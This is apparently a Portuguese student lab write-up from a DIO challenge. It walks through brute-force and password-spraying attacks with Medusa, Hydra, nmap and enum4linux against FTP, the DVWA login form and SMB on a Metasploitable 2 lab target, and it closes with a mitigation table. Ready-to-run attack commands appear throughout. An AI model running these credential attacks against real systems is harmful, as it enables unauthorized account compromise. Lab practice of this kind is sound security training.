# 🔐 Ataque de Força Bruta com Medusa e Kali Linux

Projeto prático de auditoria de segurança em ambiente controlado, utilizando a ferramenta **Medusa** no **Kali Linux** contra a máquina vulnerável **Metasploitable 2**. O objetivo é simular ataques de força bruta em diferentes serviços (FTP, Web e SMB) e documentar as respectivas medidas de mitigação.

> ⚠️ **Aviso legal:** Todos os testes foram realizados em um laboratório isolado, montado para fins exclusivamente educacionais. Executar estas técnicas contra sistemas sem autorização é crime.

---

## 📑 Índice
- [Objetivos](#-objetivos)
- [Ambiente de Laboratório](#-ambiente-de-laboratório)
- [Reconhecimento (Nmap)](#-reconhecimento-nmap)
- [Cenário 1 — Força Bruta em FTP](#-cenário-1--força-bruta-em-ftp)
- [Cenário 2 — Força Bruta em Formulário Web (DVWA)](#-cenário-2--força-bruta-em-formulário-web-dvwa)
- [Cenário 3 — Password Spraying em SMB](#-cenário-3--password-spraying-em-smb)
- [Wordlists Utilizadas](#-wordlists-utilizadas)
- [Medidas de Mitigação](#-medidas-de-mitigação)
- [Conclusão](#-conclusão)
- [Referências](#-referências)

---

## 🎯 Objetivos

- Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB);
- Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado;
- Reconhecer vulnerabilidades comuns de autenticação e propor mitigações.

---

## 🖥️ Ambiente de Laboratório

| Máquina | Função | Sistema | IP |
|---|---|---|---|
| Kali Linux | Atacante | Kali Rolling | `[IP_DO_KALI]` |
| Metasploitable 2 | Alvo vulnerável | Ubuntu 8.04 | `[IP_DO_ALVO]` |

- **Virtualizador:** VirtualBox
- **Configuração de rede:** Rede Interna / Host-Only (rede `labsec`), isolando o laboratório da internet.

**Validação de conectividade entre as máquinas:**
```bash
ping -c 3 [IP_DO_ALVO]
```
![Teste de ping](images/ping-teste.png)

---

## 🔎 Reconhecimento (Nmap)

Antes de atacar, é preciso saber quais serviços estão expostos no alvo.

```bash
nmap -sV [IP_DO_ALVO]
```

- `-sV` → identifica os serviços e suas versões.

**Resultado:** foram identificadas as portas `[ex.: 21/FTP, 80/HTTP, 139-445/SMB]` abertas.

![Scan Nmap](images/nmap-scan.png)

---

## 📁 Cenário 1 — Força Bruta em FTP

Ataque de força bruta ao serviço FTP (porta 21), testando combinações de usuário e senha.

```bash
medusa -h [IP_DO_ALVO] -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp
```

- `-h` → host alvo
- `-U` → arquivo com a lista de usuários
- `-P` → arquivo com a lista de senhas
- `-M ftp` → módulo do serviço FTP

**Resultado:** credencial válida encontrada → `[usuario:senha]`

![Medusa FTP](images/medusa-ftp.png)

**Validação do acesso:**
```bash
ftp [IP_DO_ALVO]
# login com a credencial descoberta
```
![Acesso FTP validado](images/ftp-acesso.png)

---

## 🌐 Cenário 2 — Força Bruta em Formulário Web (DVWA)

Automação de tentativas de login no **DVWA** (Damn Vulnerable Web Application), hospedado no Metasploitable em `http://[IP_DO_ALVO]/dvwa/`.

> 💡 Login inicial do DVWA: `admin` / `password`. Nível de segurança configurado em **Low** para o teste.

Primeiro, capture os campos do formulário (nome dos inputs e a mensagem de erro) inspecionando a página. Depois, rode o Medusa com o módulo de formulário web:

```bash
medusa -h [IP_DO_ALVO] -u admin -P wordlists/senhas.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m FORM-DATA:"post?username=admin&password=&Login=Login" \
  -m DENY-SIGNAL:"login failed"
```

> ℹ️ Os parâmetros do formulário (`username`, `password`, mensagem de falha) variam conforme a versão. Ajuste-os ao que você viu ao inspecionar a página.

**Alternativa com Hydra** (muitas vezes mais simples para formulários web):
```bash
hydra -l admin -P wordlists/senhas.txt [IP_DO_ALVO] \
  http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:login failed"
```

**Resultado:** senha válida encontrada → `[senha]`

![Ataque DVWA](images/dvwa-ataque.png)

---

## 🗂️ Cenário 3 — Password Spraying em SMB

Diferente da força bruta clássica (muitas senhas em um usuário), o **password spraying** testa **uma senha comum em vários usuários**, reduzindo o risco de bloqueio de conta.

**1. Enumeração de usuários:**
```bash
enum4linux -U [IP_DO_ALVO]
```
![Enumeração SMB](images/smb-enum.png)

**2. Password spraying com Medusa (módulo smbnt):**
```bash
medusa -h [IP_DO_ALVO] -U wordlists/usuarios.txt -p "msfadmin" -M smbnt
```

- `-p` (minúsculo) → testa **uma única senha** contra todos os usuários da lista.

**Resultado:** usuário(s) com a senha testada → `[usuario]`

![Medusa SMB](images/medusa-smb.png)

**3. Validação do acesso com smbclient:**
```bash
smbclient -L //[IP_DO_ALVO]/ -U [usuario]
```
![Acesso SMB validado](images/smb-acesso.png)

---

## 📝 Wordlists Utilizadas

Para o laboratório foram criadas listas curtas e didáticas, incluindo credenciais fracas comuns.

- [`wordlists/usuarios.txt`](wordlists/usuarios.txt)
- [`wordlists/senhas.txt`](wordlists/senhas.txt)

> Em cenários reais, o Kali já traz wordlists robustas em `/usr/share/wordlists/` (ex.: `rockyou.txt`).

---

## 🛡️ Medidas de Mitigação

| Vetor | Risco | Mitigação recomendada |
|---|---|---|
| **Geral** | Senhas fracas e previsíveis | Política de senhas fortes (tamanho mínimo, complexidade, troca periódica) |
| **Geral** | Tentativas ilimitadas de login | Bloqueio de conta após N tentativas (*account lockout*) e *rate limiting* |
| **FTP** | Tráfego e credenciais em texto puro | Substituir FTP por **SFTP/FTPS**; desativar login anônimo |
| **Web (DVWA)** | Ausência de proteção no login | **CAPTCHA**, autenticação multifator (MFA) e *delay* progressivo entre tentativas |
| **SMB** | Enumeração de usuários e spraying | Desativar SMBv1; restringir acesso por firewall; monitorar logins falhos; MFA |
| **Monitoramento** | Ataques passam despercebidos | Centralizar logs (SIEM) e criar alertas para picos de falha de autenticação |

---

## ✅ Conclusão

`[Escreva aqui 2–3 frases com o que você aprendeu: como serviços mal configurados e senhas fracas abrem portas, e por que a combinação de política de senhas + bloqueio de tentativas + MFA é tão eficaz contra força bruta.]`

---

## 📚 Referências

- [Kali Linux – Documentação Oficial](https://www.kali.org/)
- [Medusa – Documentação](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Nmap – Manual Oficial](https://nmap.org/book/)

---

> Projeto desenvolvido como parte do desafio da **DIO (Digital Innovation One)**.
